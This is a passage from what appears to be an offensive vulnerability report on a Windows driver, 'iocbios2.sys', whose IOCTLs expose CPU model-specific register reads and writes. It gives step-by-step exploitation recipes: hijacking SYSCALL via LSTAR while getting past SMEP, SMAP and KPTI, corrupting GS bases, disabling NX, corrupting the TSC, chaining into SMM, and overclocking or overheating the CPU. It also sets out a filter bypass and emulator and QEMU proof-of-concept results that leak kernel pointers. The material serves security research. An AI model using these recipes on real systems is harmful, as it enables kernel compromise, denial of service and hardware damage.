- `MSR_PKG_POWER_LIMIT` 0x610: PL1 [14:0], enable [15], clamp [16], time window [23:17]; PL2 [46:32], enable [47], clamp [48], window [55:49]; lock bit [63]. Unit scale from `MSR_RAPL_POWER_UNIT` 0x606. PP0/PP1 limits 0x638/0x640 same layout.
- `MSR_UNCORE_RATIO_LIMIT` 0x620: max [6:0], min [14:8] (Linux uncore-frequency driver masks); 0x621 [6:0] current ratio.
- `IA32_TEMPERATURE_TARGET` 0x1A2: target temp [23:16], TCC offset [15:8]. `IA32_THERM_STATUS` 0x19C / `IA32_PACKAGE_THERM_STATUS` 0x1B1 digital readout [22:16] = TjMax − temp, PROCHOT bit0, power-limit bit10.
- `IA32_POWER_CTL` 0x1FC (bit19 EE per Linux header) and `MSR_MISC_PWR_MGMT` 0x1AA — model-specific power controls.

## 4. Exploitation recipes

### 4.1 Syscall redirection into user memory (SMEP / SMAP / KPTI interactions) — conditional on non-allowlisted write

**Reachability:** `IA32_LSTAR` (0xC0000082), `STAR`, `CSTAR`, `FMASK`, `EFER` are **not** in the 46-entry allow-list. `0x2424/0x2440/0x2430` reject them with `0xC0000022` (emulator-proven); `0x2444` can only read. Therefore the classic “write LSTAR → syscall jumps to user shellcode” recipe requires chaining a kernel-write primitive (e.g., use the existing `0x248C`+`0x201C` physical write / PTE redirect to patch a kernel byte, or a separate kernel exploit, to issue `WRMSR 0xC0000082` or patch the instruction stream). It is nevertheless the highest-value target once *any* arbitrary kernel write exists, so the constraints are analysed here.

**Step-by-step (assuming WRMSR ability on target CPU(s)):**
1. Leak current LSTAR/FMASK/STAR/EFER via `0x2444` (recon; save for restore).
2. Allocate a user page, map it RX (and RW for the stub data), write ring-0 payload, record its user virtual address `V`.
3. Set `FMASK` to clear TF/DF/IF/AC on entry. Real WinPE 19041 read via 0x2444 gave `FMASK=0x0000000000004700` (clears TF|IF|DF|NT, **not AC bit18**). If FMASK is left as-is, a user thread can set AC (`stac`/POPF) before `syscall` so the ring0 payload inherits AC=1, disabling SMAP for user-page data accesses (including the user stack); SMEP still blocks instruction fetch from a U/S=1 page.
4. Ensure STAR CS/SS are valid kernel selectors (usually already 0x0010/0x0018; leaked STAR includes values).
5. `WRMSR 0xC0000082 = V` (per-CPU; must write all CPUs to cover syscall migration; use `0x2440` if write path supported or loop per CPU).
6. Trigger `syscall` from a user thread. CPU enters CPL0 at `V` with:
   - RSP still the user stack; RCX = return RIP; R11 = user RFLAGS; GS base still user GS (Windows entry stub normally starts with `swapgs`).

**CPU/mitigation constraints:**
- **SMEP (CR4 bit 20, normally on):** CPL0 instruction fetch from a U/S=1 user page causes #PF before the first instruction executes. Without SMEP cleared, the payload must start in a supervisor-mapped page instead (e.g., point LSTAR to a kernel gadget/stack-pivot, or patch a supervisor PTE). If chaining arbitrary kernel write, clearing CR4.SMEP (or CR4.SMAP) is possible via code/PTE; alternatively use a kernel-resident shellcode buffer in an executable supervisor page.
- **SMAP (CR4 bit 21, normally on):** Does not block instruction fetch but blocks CPL0 data accesses (including user stack frames) to U/S=1 pages unless RFLAGS.AC=1. On SYSCALL, FMASK typically clears AC, so a user-page payload must avoid stack/memory data accesses until it executes `stac` or clears CR4.SMAP. A register-only stub that does `mov rax, cr4; and rax, ~((1<<20)|(1<<21)); mov cr4, rax` (no memory operands) works if SMEP is already off; SMEP blocks the fetch otherwise.
- **KPTI / KVA shadow:** On pre-Ice Lake Windows with KVA shadow enabled, `LSTAR` points to `KiSystemCall64Shadow`, which is mapped in both the user (shadow) and kernel page tables. When the CPU takes SYSCALL it has **not** switched CR3 yet — it executes the LSTAR target on the user CR3. Pointing LSTAR at a user page therefore works (the user page is mapped; SMEP/SMAP are the blockers), and the payload runs with user CR3 (kernel mappings absent except the KVA shadow region). Kernel CR3 is not loaded until the stub switches it.
  - Consequences: ring0 code on user CR3 can directly read/write the user process's page tables and CR4, disable SMEP/SMAP via CR4 (register-only), and could locate the kernel via MSR LSTAR read, but to modify kernel virtual memory it must either load the kernel CR3 (e.g., read a kernel CR3 value or use the KVA-shadow CR3) or operate through physical/self-mapped pages. Even without kernel CR3, one can patch the current process's PTE to make a user page supervisor, or modify CR4/EFER and restore LSTAR before returning.
  - If KPTI is off (Meltdown-resistant CPUs or disabled mitigation), SYSCALL executes on the normal kernel CR3 (full user+kernel map) — same payload works, and kernel memory is directly addressable.
- **Return path:** payload must restore LSTAR to the leaked original (and any other state), perform `swapgs` as needed (it may not have been executed yet; user GS is active), and return via `sysretq` with RCX=user RIP and R11=user RFLAGS, or jump to original KiSystemCall64 entry with the right conventions. `sysretq` requires canonical RCX and valid user CS/SS from STAR. If payload only executes `swapgs; jmp original_LSTAR`, it preserves Windows entry assumptions; but original LSTAR expects RCX/R11, which SYSCALL already set. Ensure GS/KERNEL_GS_BASE are consistent (SWAPGS once).
- **Which CPUs:** SYSCALL on a migrated thread uses that CPU's LSTAR; either write all CPUs (0x2440 loop/per-CPU) or pin the exploit thread with affinity.
- **Alternate route with only allow-listed MSRs?** No MSR allow-listed write redirects syscall entry. `IA32_MISC_ENABLE`/HWP/TSC do not change LSTAR. So without a kernel write, syscall redirect is unavailable; `0x2444` still gives the LSTAR address for KASLR.

### 4.2 Disabling NX / CE (Control-flow Enforcement)

- **`XD_DISABLE` (IA32_MISC_ENABLE bit 34) — allow-listed write.** Set via `0x2424`/`0x2430` on every CPU (or broadcast `0x2440`): `SetValue = old | (1ULL<<34)`. Intel SDM states this disables the XD feature and reports XD unsupported via CPUID.80000001H:EDX[20]. 
  - Verify with `0x2444`/`0x2420` readback of 0x1A0 and user-mode CPUID.80000001h:EDX bit 20 before/after.
  - Caveat: on a live 64-bit OS `EFER.NXE` is set (leaked via 0x2444). Behaviour when `XD_DISABLE=1` while `EFER.NXE=1` is model-dependent; some CPUs require `EFER.NXE=0` (not writable via allow-list) or may only ignore the XD flag in paging structures. Validate readback + page-execution test on target silicon. Restore bit 34 afterwards.
- **CE / CET:** The CET MSRs (`IA32_U_CET` 0x6A0, `IA32_S_CET` 0x6A2, SSPs 0x6A4–0x6A8, XSS 0xDA0) are readable via `0x2444` but not allow-listed for write, so their state can be inspected but not disabled through the MSR path. If “CE” means `CR0.CD/CE` cache enables, those are CR bits (not MSRs) reachable only via a kernel write / CPUID path; not affected by MSR IOCTLs except through `PAT`/`MTRR` (read-only here).

### 4.3 Modifying GS / KERNEL_GS_BASE — conditional reads, kernel-write recipe

- Read via `0x2444`: `IA32_GS_BASE` = KPCR per CPU in DPC context; `IA32_KERNEL_GS_BASE` = user GS base (TEB pointer) of the interrupted thread; `IA32_FS_BASE` = FS base. This lets an attacker enumerate per-CPU KPCR addresses and sample other processes' TEB base addresses (cross-process user address leak).
- Write via allow-list: **not possible** (`0xC0000100/101/102` not in the 46 entries; 0x2424 returns 0xC0000022). With an arbitrary kernel write (or if a future bug widens the allow-list):
  - Overwrite `KERNEL_GS_BASE` on a CPU with an attacker-controlled value; the next `SWAPGS` on kernel entry/exit exchanges it with `GS_BASE`; kernel `gs:[...]` accesses (KPCR/current thread/stack) then read attacker data. With SMAP on, ensure CR4.SMAP off or the fake GS page mapped supervisor; with KPTI, kernel CR3 includes user mappings only if configured (user mappings are present in kernel CR3, yes), supervisor PTE via page-table patch avoids SMAP.
  - Overwrite `GS_BASE` while in kernel (or set KERNEL_GS_BASE so that an exit SWAPGS loads fake GS) to redirect per-CPU state/current thread pointers and seize control on next interrupt/syscall.
  - Must be done per-CPU (or broadcast) consistently; corrupting one CPU's GS base and then scheduling user code leads to crash/control depending on timing. Rank conditional high; requires coupling with a kernel write (e.g., 0x201C physical write).

### 4.4 Corrupting timing (TSC / TSC_ADJUST / TSC_AUX / MPERF/APERF)

**Available write: IA32_TSC 0x10 (allow-listed).**
- Direct write (`0x2424` with ClearMask=~0 on a pinned thread, or `0x2430` direct) sets that CPU's TSC to an arbitrary 64-bit value. `value = current - delta` can rewind time; `current + delta` can jump forward.
- Broadcast (`0x2440` cpu_mask) writes the same 64-bit value on each selected CPU with a separate per-CPU DPC sequentially; CPUs receive the value microseconds apart → residual cross-CPU skew. `0x2444` reading 0x10 per CPU measures skew.
- Effects on Windows:
  - Windows uses invariant TSC (or Hyper-V reference counter) as QPC/timebase; per-CPU TSC shifts cause `KeQueryPerformanceCounter` discontinuities, timer mis-expiry, scheduler tick jitter, clock/uptime changes, potential clock-interrupt bugcheck (0x101) if skew violates sync invariants, and cross-CPU time inconsistencies (timestamps in logs, TLS/Kerberos/cert validity, RNG seeding, anti-replay windows). Large forward jumps can make timers fire immediately (storms), large backward jumps can stall delays/timeouts.
  - The TSC is per logical CPU; rewriting only CPU0 makes two CPUs disagree. Windows may attempt to resync or fall back to HPET/APIC timer on some versions; test on target. Under a hypervisor (Hyper-V/VMware/QEMU), TSC writes may be trapped/scaled and effects differ (QEMU TCG writeback result in §8).
  - `IA32_TSC_ADJUST` (0x3B) lets you read whether the CPU has an adjustment offset; it is **not** allow-listed for write (0x2424 rejects). `IA32_TSC_AUX` (0xC0000103) is also read-only to the driver. If a kernel write exists, writing TSC_ADJUST or TSC_AUX (CPU-id mismatch affects RDTSCP consumers/Hyper-V) gives another time-corruption vector.
  - `MPERF/APERF/PPERF` read via 0x2444 gives frequency-independent timing side-channel helpers; not writable.

### 4.5 Disabling SMT / mitigations

- **SMT:** No architectural SMT-disable bit exists in the 46-entry allow-list (verified list; IA32_MISC_ENABLE has no SMT bit on Intel; topologies are read-only via CPUID). You can change apparent CPUID capabilities with MISC_ENABLE bit22 (`LIMIT_CPUID`, hiding leaf 0x80000001/leaf7), disable turbo (bit38), disable EIST (bit16), or change HWP/P-state requests, but true SMT off requires OS/ACPI hotplug or a model-specific/BIOS MSR (readable via 0x2444 if you know the model ID; not writable). If a kernel write is chained, `MSR 0x1A0` has no SMT bit; check model-specific `MSR 0x...` (e.g., some Xeon SMT control registers) on target.
- **Mitigations:** `IA32_SPEC_CTRL` (0x48), `IA32_PRED_CMD` (0x49), `IA32_ARCH_CAPABILITIES` (0x10A), `TSX_CTRL` (0x122), `MCU_OPT_CTRL` (0x123) are **not** writable through the driver; 0x2444 reads their current values so attacker can confirm which mitigations are active/off before timing or transient-execution attacks. `IA32_MISC_ENABLE` can hide mitigation features from software via `LIMIT_CPUID` (leaf 7 -> SMEP/SMAP/SPEC_CTRL presence hidden), and `XD_DISABLE` removes NX. `MSR 0x1A0` bit 34/22 are the main allow-listed “security feature” toggles; select BHI/IBRS/STIBP disabling needs a kernel write to 0x48.

### 4.6 Triggering SMM / thermal / overclock

- **SMM chain (cross-primitive, high value):**
  1. `0x2444` read `SMRR_PHYS_BASE` 0x1F2 / `SMRR_PHYS_MASK` 0x1F3 (SMRAM base/mask, lock) and `SMBASE` 0x9E if available; read `IA32_APIC_BASE` 0x1B to identify BSP.
  2. Combine with existing arbitrary physical write (`0x248C`+`0x201C`) to modify SMRAM if `D_LCK`/SMRR lock is not set; combine with I/O-port write primitives (`0x2484/0x2488` port 0xB2 APM_CNT) to trigger SMI; SMM handler executes attacker bytes. Even if SMRAM locked, `0x2444` gives the SMRAM physical range for targeted snooping or cache-coherency tricks (SMRR cache-type mismatch).
  3. `0x150` OC mailbox writes may cause the firmware/SMM (or Pcode) to process overclock requests; the driver registers `\Callback\OcMailboxGTChangeCallback` for mailbox-change notification, showing ACPI/firmware event linkage.
- **Thermal loop:** poll therm status (`0x19C`/`0x1B1` via 0x2420/0x2444) and limit reasons (`0x690`/`0x6B0`/`0x64F`), then raise `TURBO_RATIO_LIMIT`/`PKG_POWER_LIMIT`/HWP max and EPP=0; watch temperatures from therm readout [22:16] = TjMax−temp. Can push CPU toward thermal limit or (with raised TCC offset in 0x1A2) beyond normal throttling; alternatively lower 0x1A2 TCC offset to force early PROCHOT throttling/DoS.
- **Overclock/underclock primitives (all allow-listed writes):**
  - `0x1AD/0x1AE/0x1AF` turbo ratio limits: set per-core-count bytes (e.g., 0x28 = 40×100MHz all-core) — overclock if not fused/locked; 0x06–0x08 = severe underclock.
  - `0x64C` TURBO_ACTIVATION_RATIO: set activation ratio; bit31 lock.
  - `0x64B` CONFIG_TDP_CONTROL: select TDP level if supported; read 0x648–0x64A first.
  - `0x610/0x638/0x640` RAPL power limits: raise PL1/PL2/clamp bits (unless lock bit63) for thermal overdrive; set tiny values to throttle; time windows control response.
  - `0x620` UNCORE_RATIO_LIMIT: set max/min uncore ratio for bandwidth over/under-clock.
  - `0x199` IA32_PERF_CTL / `0x774` HWP_REQUEST / `0x770` PM_ENABLE: pin p-state; `0x770` can enable HWP (bit0) or disable it so OS/PERF_CTL path used; `0x1AA` MISC_PWR_MGMT model-specific.
  - `0x1A0` MISC_ENABLE: TURBO_DISABLE bit38, EIST bit16, TM1/TM2 bits3/13, L3CACHE_DISABLE bit6 (huge perf/thermal), prefetch bits.
  - `0x1FC` POWER_CTL / `0x1AA` MISC_PWR_MGMT: model-specific power/energy-efficiency controls.
- **OC mailbox 0x150 (filter bypass):** Use `0x2424`/`0x2440` with command bytes rejected by the filter (0x00, 0x03, 0x06, 0x08–0x0F, 0x20+, or illegal param/flag) or `0x2430` for allowed commands. Read back responses with `0x2420`/`0x2444`. The exact meaning of undocumented commands is platform/Pcode-specific; likely targets are ratios/voltage offsets/fan/commit actions. Treat as exploratory; could cause firmware hangs/overvoltage; verify on real Intel hardware, not QEMU (QEMU does not model 0x150).
- **PMU/PMI storm / perf corruption:** write `0x38D`/`0x38F` to enable fixed counters with PMI and write `0x30A/0x30B` near overflow → PMI/NMI storm or watchdog interference; or write 0 to `0x38F` to disable all counters (blind performance monitoring/anti-cheat). Fixed counter 0x309 is not allow-listed; 0x30A/0x30B are.

### 4.7 Cross-CPU broadcast hazards (0x2440 / 0x2444)

1. **Infinite wait, no timeout:** both IOCTLs wait with `KeWaitForSingleObject(..., Timeout=NULL)` after queuing a DPC to each selected CPU. A target CPU that is in SMM, stuck in VM-exit, in a deep C-state that fails to wake, or taken offline between `KeQueryActiveProcessors()` and DPC delivery will hang the calling thread in kernel mode indefinitely (thread unkillable; if called under a lock, cascades). Weaponize by first wedging a CPU (e.g., corrupting its TSC/PERF_CTL/IDT state) then issuing broadcast from victim context; or race CPU hotplug.
2. **Non-atomic sequence / per-CPU skew:** updates are per-CPU DPCs with a full wait between them. Values that must be identical across CPUs (TSC, MISC_ENABLE, power limits) are actually written at different times; TSC broadcast produces measurable skew; if a DPC fails, some CPUs updated, others not; 0x2440 hides all failures (status always 0).
3. **Per-CPU RMW with same mask/value:** for ClearMask != ~0, each CPU reads its own old value and computes `value | (old & ~mask)`. Divergent old values produce divergent results; serialized updates can race with OS writes to same MSR.
4. **Processor-group truncation:** `KeQueryActiveProcessors()` returns the active mask for the calling processor's group only. On >64-logical-CPU systems (multi-group), `0x2440`/`0x2444` can only touch CPUs in the caller's group; mask bits 0..63 map to that group's CPUs. This silently leaves other groups with old MSR state (e.g., TSC/MISC_ENABLE/turbo/power) → system-wide inconsistency and potential resync bugchecks; also breaks “broadcast to all CPUs” assumptions in exploit recipes.
5. **Bit-index mapping and holes:** output/CPU numbering in 0x2444 uses the bit position in the mask (not a compacted CPU index); a sparse mask 0x5 samples CPU0 and CPU2 and writes results to CPU slots 0 and 2. `SampledCpuMask` reports the actual mask. On systems with offline CPUs inside mask, bit holes mean missing CPU slots.
6. **IRQL 2 window:** driver raises IRQL to 2 around `KeInsertQueueDpc` and restores it; DPC runs at dispatch level with interrupts blocked; writing MSRs that trigger SMI or long microcode operations stalls that CPU and all higher-priority work during wait.
7. **0x2440 does not validate `ClearMask==~0` path size?** input length checked (>= 0x1C), fine; but if OutputBufferLength < 4, status 0xC0000023 without writes. If `ProcessorMask` includes >64 bits impossible (u64).

### 4.8 Conditional recipes for non-allowlisted MSR writes (if chained with kernel write)

| MSR | Write value | Effect |
|---|---|---|
| 0xC0000082 LSTAR | user/kernel shellcode address (per CPU) | SYSCALL hijack (see §4.1). |
| 0xC0000081 STAR | kernel/user CS/SS | change privilege selectors; bad value → #GP on syscall/return. |
| 0xC0000084 FMASK | 0 (no clearing) or crafted | keep AC/TF/DF/interrupts on syscall entry; enables SMAP-window or single-step exploitation; `FMASK=0` leaves IF set on entry. |
| 0xC0000080 EFER | clear NXE (bit11), clear SCE (bit0) | disable NX globally (if clearing NXE permitted) or disable SYSCALL (#UD); set SVME for SVM? Intel ignores/GP. |
| 0xC0000101/102 | fake KPCR / TEB pointers | GS/KERNEL_GS_BASE attack (§4.3). |
| 0x277 PAT | set entries to WC/UC/WT | memory-type aliasing/coherency attacks (needs WBINVD/sync). |
| 0x2FF / MTRR pairs | alter physical memory types | cache/coherency corruption, DMA aliasing (needs all-CPU update+WBINVD). |
| 0x48 SPEC_CTRL | 0 | disable IBRS/STIBP/SSBD per CPU → reopen Spectre/MDS mitigations. |
| 0x49 PRED_CMD | bits 0/1 | trigger IBPB/SBPB; write-only command (not in allow-list). |
| 0x1D9 DEBUGCTL | LBR/BTS bits | start/stop LBR/BTS, freeze on PMI, leak branches via 0x2444. |
| 0x3F1/0x600 | PEBS enable / DS buffer addr | point PEBS/DS buffer to attacker memory (if not write-protected) → kernel writes records to user page / DMA-like leak. |

## 5. New / independently confirmed bugs in the MSR path

| # | Bug | Root cause / exact detail | Proof status |
|---|---|---|---|
| B1 | `0x2440` RMW write of uninitialized stack qword on RDMSR fault | `IocApplyMsrUpdateDpc` (0x140003190): `else if (IocReadMsr(...,&Value) < 0) v6 = Value;` with `Value` never initialized. On fault it WRMSRs stack residue. | Emulator: fault on 0x1A0 caused IocWriteMsr(0x1A0, 0xcccccccccccccccc). Static confirmed. |
| B2 | `0x2444` allow-list verdict discarded | Dispatch sets status 0xC0000022 / info 0 for a non-allowed nonzero slot, then unconditionally calls collector and overwrites status=0 / info=0x818. Disallowed MSRs are still read on every selected CPU. | Emulator: slots LSTAR/FMASK/EFER/KERNEL_GS_BASE all read, status=0, info=0x818. Existing report also saw 0xC0000082 via 0x2444. |
| B3 | `0x2440` hides write failures | `IocBroadcastMsrUpdate` sets `*Status = 0` unconditionally; `IocApplyMsrUpdateDpc` discards `IocWriteMsr` status. Output always 0 (even if WRMSR #GP on all CPUs). | Emulator: faulted WRMSR on CPU1, dev status 0, output 0. |
| B4 | `0x2424` RMW race | `IocUpdateMsrBits` does unlocked `RDMSR; compute; WRMSR` in caller thread; concurrent 0x2424 calls or OS driver updates to same MSR can lose bits / interleave. Two threads can defeat atomic update of e.g. MISC_ENABLE or TSC. | Static (code); not dynamically raced yet. |
| B5 | Infinite wait in `0x2440`/`0x2444` | `KeWaitForSingleObject(..., Timeout=NULL)` per target-CPU DPC; no timeout, no CPU-hotplug guard between `KeQueryActiveProcessors()` and `KeSetTargetProcessorDpc`. Target CPU offline/stuck → calling thread blocks forever. Also 64-CPU group truncation. | Static (code). |
| B6 | 0x2420 fault read leaks constant stack residue, not arbitrary stack | `IocReadMsrToBuffer` copies uninitialized `Src` (aliases dispatcher home/shadow slot overwritten by gate helper). Returns IRP success + 8 bytes. Emulator shows 0x15; sibling static analysis reports constant. | Emulator + cross-agent analysis. Useful as #GP oracle/oddity, not a ranged stack leak. |
| B7 | 0x150 OC filter bypass | `0x2424`/`0x2440` skip `IocOcMailboxRequestIsAllowed`; `0x2430` calls it. 0x2424 accepts all 720 tested (cmd,param,flag) triples; 0x2430 only 116. | Emulator matrix (full). |
| B8 | 0x2444 uses TSC from calling CPU, not sampled CPUs | Output +0x8 `Sample->Tsc = __rdtsc()` in caller context; per-CPU timing not provided except by reading 0x10 in a slot. Minor measurement caveat. | Static. |

Note: B1/B2/B3 overlap with findings relayed by `emulator-fuzzer` and `hpet-oc-mailbox`; this report independently reproduces them in a dedicated MSR test harness with exact offsets and outputs.

---

## 6. Dynamic validation

### 6.1 Unicorn emulator (every MSR test passes)

Harness: `ioc_emu_msr.py` (copy of package emulator with driver path patched to `target/iocbios2.sys` and per-CPU hooks added), test suite `msr_tests.py`. Output saved in `artifacts/msr_tests_output.txt`.

What was proven:
1. **0x2444 arbitrary read (T1):** CPU mask 0x3, slots `[0xC0000082 LSTAR, 0xC0000084 FMASK, 0xC0000080 EFER, 0xC0000102 KERNEL_GS_BASE]`; all four are outside the allow-list. Device status 0, info 0x818, 8 IocReadMsr calls (4 per CPU), per-CPU values returned at `0x18 + 8*(cpu + 64*slot)`; values match the mock per-CPU MSR file. Sparse mask 0x5 (T2) reads CPUs 0 and 2 with output indexed by bit position; zero slot skipped; `0xDEADBEEF` read on both CPUs.
2. **0x2424 semantics (T3):** RMW `new = value | (old & ~mask)` verified (`old=0x40001`, mask=0xFF, value=2 → `0x40002`); OR with mask=0 → `0x4000040002`; direct write mask=~0 → TSC `0x1122334455667788`; non-allow-listed LSTAR → device status `0xC0000022`, no write; WRMSR #GP → IRP status 0/info 4, 4-byte output `0xC0000001`.
3. **0x150 filter matrix (T4):** 48 commands × 5 params × 3 flags = 720 triples through both 0x2430 and 0x2424. 0x2430 accepted 116, rejected 604; 0x2424 accepted all 720 with status 0 and actual IocWriteMsr. Command table in §1.6; rejected commands include 0x00,0x03,0x06,0x08–0x0F,0x20–0x2F.
4. **0x2440 broadcast (T5):** CPU mask 0x5 targets CPU0 and CPU2 (trace [0,2]), RMW result matches; full 64-bit direct write `0x1122334455667788` replicated to CPU0/1; LSTAR rejected; write #GP still status 0; RMW RDMSR fault writes `0xcccccccccccccccc` to MSR (B1).
5. **0x2420 fault leak (T6):** faulting allowed MSR 0x606 returns IRP success, info 8, stack residue `0x15` (constant-like). **0x2444 fault slot (T7):** fault returns 0 (Sample memset), bitmask set.
6. Allow-list table verified by disassembly: `IocMsrIndexIsAllowed` @0x1400070A0 loads `0x1400041A0` and loops 0x2E (46) entries; exact list extracted.

### 6.2 Real-kernel WinPE/QEMU validation

**Probe:** `msr_probe.c` (compiled `msr_probe.exe`, statically linked x64; planted as `/ioc/ioc_poc.exe` in a rebuilt boot.wim or as `IOCEXP.EXE` via `fatutil.py`), run inside the package WinPE under QEMU TCG (`-accel tcg,thread=multi -smp 2 -m 2048 -cpu max -machine pc`). Probe installs/starts `iocbios2`, enables `SeAuditPrivilege`/`SeSystemEnvironmentPrivilege`, then:
- A: 0x2444 read of ~80 MSRs (LSTAR/STAR/CSTAR/FMASK/EFER/FS/GS/KERNEL_GS/TSC_AUX/TSC_ADJUST/PAT/MTRR_DEF/APIC_BASE/SPEC_CTRL/PRED_CMD/DEBUGCTL/PLATFORM_INFO/MISC_ENABLE/PERF_CTL/TEMP_TARGET/THERM/PKG_THERM/0x150/HWP_REQUEST/PKG_POWER_LIMIT/UNCORE/0x300/0x38F/0x38D/PEBS/DS_AREA/VMX/LBR/SYSENTER/0x17/0x35/0x8b/0x1AA/0x1AC/0x1AD-1AF/0x1FC/0x601/0x602/0x606/0x611/0x614/0x638-0x641/0x690/0x6B0/0x648-0x64F/0x770/0x30A/0x30B/0x10/x2APIC) on CPU mask 0x3.
- B: 0x2420 vs 0x2444 value comparison for all 46 allow-listed MSRs (finds faulting/leaky ones).
- C1: TSC write on CPU0 via 0x2424, per-CPU 0x2444 TSC read, then 0x2440 broadcast TSC sync.
- C2: MISC_ENABLE toggle via 0x2424, XD_DISABLE bit34 write + CPUID.80000001:EDX[20] before/after, per-CPU 0x2440 toggle with 0x2444 readback.
- C3: PERF_CTL 0x199 p-state writes.
- C4: 0x150 cmd=0x30 via 0x2430 (should reject) vs 0x2424 (should accept), readback.
- C5: 0x2424 write-status scan over the whole 46-entry allow-list (identifies WRMSR #GP/faulting allowed MSRs on QEMU TCG).
- C6: 0x2440 TSC write to CPU1 only, then per-CPU 0x2444 readback, then resync.

**Result: PASS on real Windows kernel (WinPE 10.0.19041.1, QEMU TCG, 2 vCPU, `-cpu max`).** Full log: `artifacts/qemu_probe_HAVOC.txt` (22,272 bytes; probe completed all sections, `=== PROBE DONE ===`). Selected results:

| Probe | Real-kernel result (QEMU TCG) |
|---|---|
| `0x2444` LSTAR / CSTAR | `0xfffff807061bec80` / `0xfffff807061be7c0` on both CPUs — live kernel text pointers (KASLR leak); status 0, info 0x818 |
| `0x2444` STAR / FMASK | `STAR=0x0023001000000000` (SYSRET CS=0x23, SYSCALL CS=0x10); `FMASK=0x0000000000004700` (clears TF/IF/DF/NT; **does not clear AC/bit18**, so user-set AC can survive SYSCALL entry) |
| `0x2444` EFER | `0x0d01` = SCE|LME|LMA|NXE (NX and SYSCALL enabled) |
| `0x2444` GS_BASE (KPCR) | cpu0=`0xfffff8070582d000`, cpu1=`0xffff9d01217a8000` — per-CPU kernel pointers leaked from DPC context |
| `0x2444` KERNEL_GS_BASE | cpu0=`0x0000003cf6e39000`, cpu1=`0x0000001244af5000` — two distinct user-mode TEB/GS base pointers from interrupted threads (cross-process user address leak) |
| `0x2444` TSC_AUX / APIC_BASE | TSC_AUX cpu0=0/cpu1=1; APIC_BASE cpu0=`0xfee00900` (BSP bit8 set), cpu1=`0xfee00800` — per-CPU BSP identification works |
| `0x2444` PAT / MTRR_DEF_TYPE | PAT=`0x0007010600070106`; MTRR_DEF_TYPE=`0x0c06` (E=1, FE=1, WB) |
| `0x2444` MISC_ENABLE | `0x0000000000040001` on both CPUs (fast-strings bit0 + MONITOR FSM bit18) |
| `0x2444` SYSENTER_CS/ESP/EIP | all `0` in this WinPE image (not populated on this boot; treat zero as not-set) |
| `0x2444` VMX / x2APIC / thermal / RAPL / HWP / LBR / DS_AREA | read 0 (QEMU TCG does not model them; x2APIC not enabled on this boot) |
| `0x2420` vs `0x2444` allow-list scan | all 46 allowed MSRs returned identical values from both paths; CORE_THREAD_COUNT=`0x20002`, BIOS_SIGN_ID=`0x1000065`, PERF_STATUS=`0x00000400000003e8`, MISC_ENABLE=`0x40001`; no faulting allowed MSR on QEMU (QEMU ignores unknown WRMSR/RDMSR -> no stack-leak mismatch observed) |
| `0x2424` MISC_ENABLE write | toggle bit0: `0x40001 -> 0x40000` readback MATCH; restore MATCH; set XD_DISABLE (bit34): write `0x400040001`, readback MATCH, CPUID NX bit stayed 1 (QEMU does not emulate XD_DISABLE effect) |
| `0x2424` TSC write | write accepted (`ins=0`, IRP ret 4); QEMU TCG reports RDMSR 0x10 as 0, so readback delta = 0 - (0 - 0x100000) = 0x100000; broadcast 0x2440 to mask 0x3 and 0x2 both returned success |
| `0x2440` MISC_ENABLE broadcast | call succeeded (`ret=4`); CPU0 readback unchanged because test OR'ed bit0 which was already 1 (value-level per-CPU proof is in Unicorn T5; a repeat with clearing bit38 would show it on silicon) |
| `0x2424` PERF_CTL 0x199 | writes accepted but readback 0 (unmodeled by QEMU) |
| `0x150` filter bypass | cmd=0x30 via `0x2430` **rejected**: ok=0 err=5 ret=0xdeadbeef; same value via `0x2424` **accepted**: ok=1 ret=4 ins=0; cmd=0x10 via `0x2430` accepted: ok=1 ret=4; 0x150 readback 0 (unmodeled) |
| `0x2424` #GP scan over 46 | QEMU accepted every allowed WRMSR (ins=0); QEMU TCG does not model #GP for unimplemented MSRs, so real-silicon #GP list must be measured on hardware (candidates: 0x17, 0x35, 0x8B, 0xCE, 0x198, 0x19C, 0x1A2, 0x1AC, 0x1B1, 0x300, 0x601, 0x602, 0x606, 0x614, 0x621, 0x648–0x64A, 0x64F, 0x690, 0x6B0) |
| `0x2444` CPU mask | both calls with mask 0x3 sampled both CPUs; `cpumask@+0x10=0x3`; calls with mask 0x1 in scan set bit0 |

**Interpretation:** QEMU TCG validated the control flow and semantics but models only a few MSRs (LSTAR/STAR/CSTAR/FMASK/EFER/GS/FS/KERNEL_GS/TSC_AUX/PAT/MTRR_DEF/APIC_BASE/MISC_ENABLE/TSC(partial)/BIOS_SIGN/CORE_THREAD_COUNT/PERF_STATUS). Power/thermal/OC/VMX/x2APIC/HWP/RAPL effects need real Intel silicon; use the probe on hardware to read the actual values and detect #GP via 0x2424 output status. QEMU TCG host had heavy contention (~30+ concurrent WinPE VMs); boot took ~5 minutes; the probe itself completed cleanly.

---

## 7. Risks, assumptions, Windows-version and mitigation considerations

### 7.1 Assumptions / prerequisites
- Caller must pass the driver privilege gate (`SeAuditPrivilege` or `SeSystemEnvironmentPrivilege`) for every MSR IOCTL. On WinPE/SYSTEM both are normally present; the existing `SeSinglePrivilegeCheck` patch or token route can supply them for a low-privilege caller.
- 0x2424/0x2430 target only the calling thread's current logical CPU. To hit a chosen CPU, pin the thread (`SetThreadAffinityMask`, and on >64-CPU systems `SetThreadGroupAffinity`) and loop/busy-wait if needed. 0x2440/0x2444 target CPUs explicitly by group-relative bit index but only within the calling thread's processor group.
- The CPU model must implement the MSR; unsupported MSRs cause #GP, swallowed by 0x2420/0x2444 (values 0/stack residue) and by 0x2424/0x2430 (reported as 0xC0000001 in output). 0x2440 hides failures. Every recipe should read back via 0x2444 (arbitrary read) or 0x2420 (if allow-listed) and use `MSR_PLATFORM_INFO`/CPUID/HWP_CAPABILITIES to gate model-specific steps.
- Locks/fuses: BIOS may lock RAPL PL (0x610 bit63), turbo limits, TDP control (0x64B bit31), TAR (0x64C bit31), or enable HWP/disable EIST. Writes that hit locked MSRs either #GP (status 0xC0000001) or are ignored; always read first, write, read back.
- Hardware safety: overclock/thermal recipes can overheat, hang, or damage silicon; TSC rewinds can bugcheck Windows; MISC_ENABLE bit6 (L3 disable) / bit34 can destabilize. Restore values per CPU; run on test systems.

### 7.2 Windows-version specifics
- Pointers: `LSTAR` target (`KiSystemCall64` vs `KiSystemCall64Shadow`) and `SYSENTER_EIP` RVAs depend on ntoskrnl build. Use the leaked pointer directly for base-relative gadgets or resolve via the pinned reference image / PDB signature; do not hardcode a single 19041 RVA across versions.
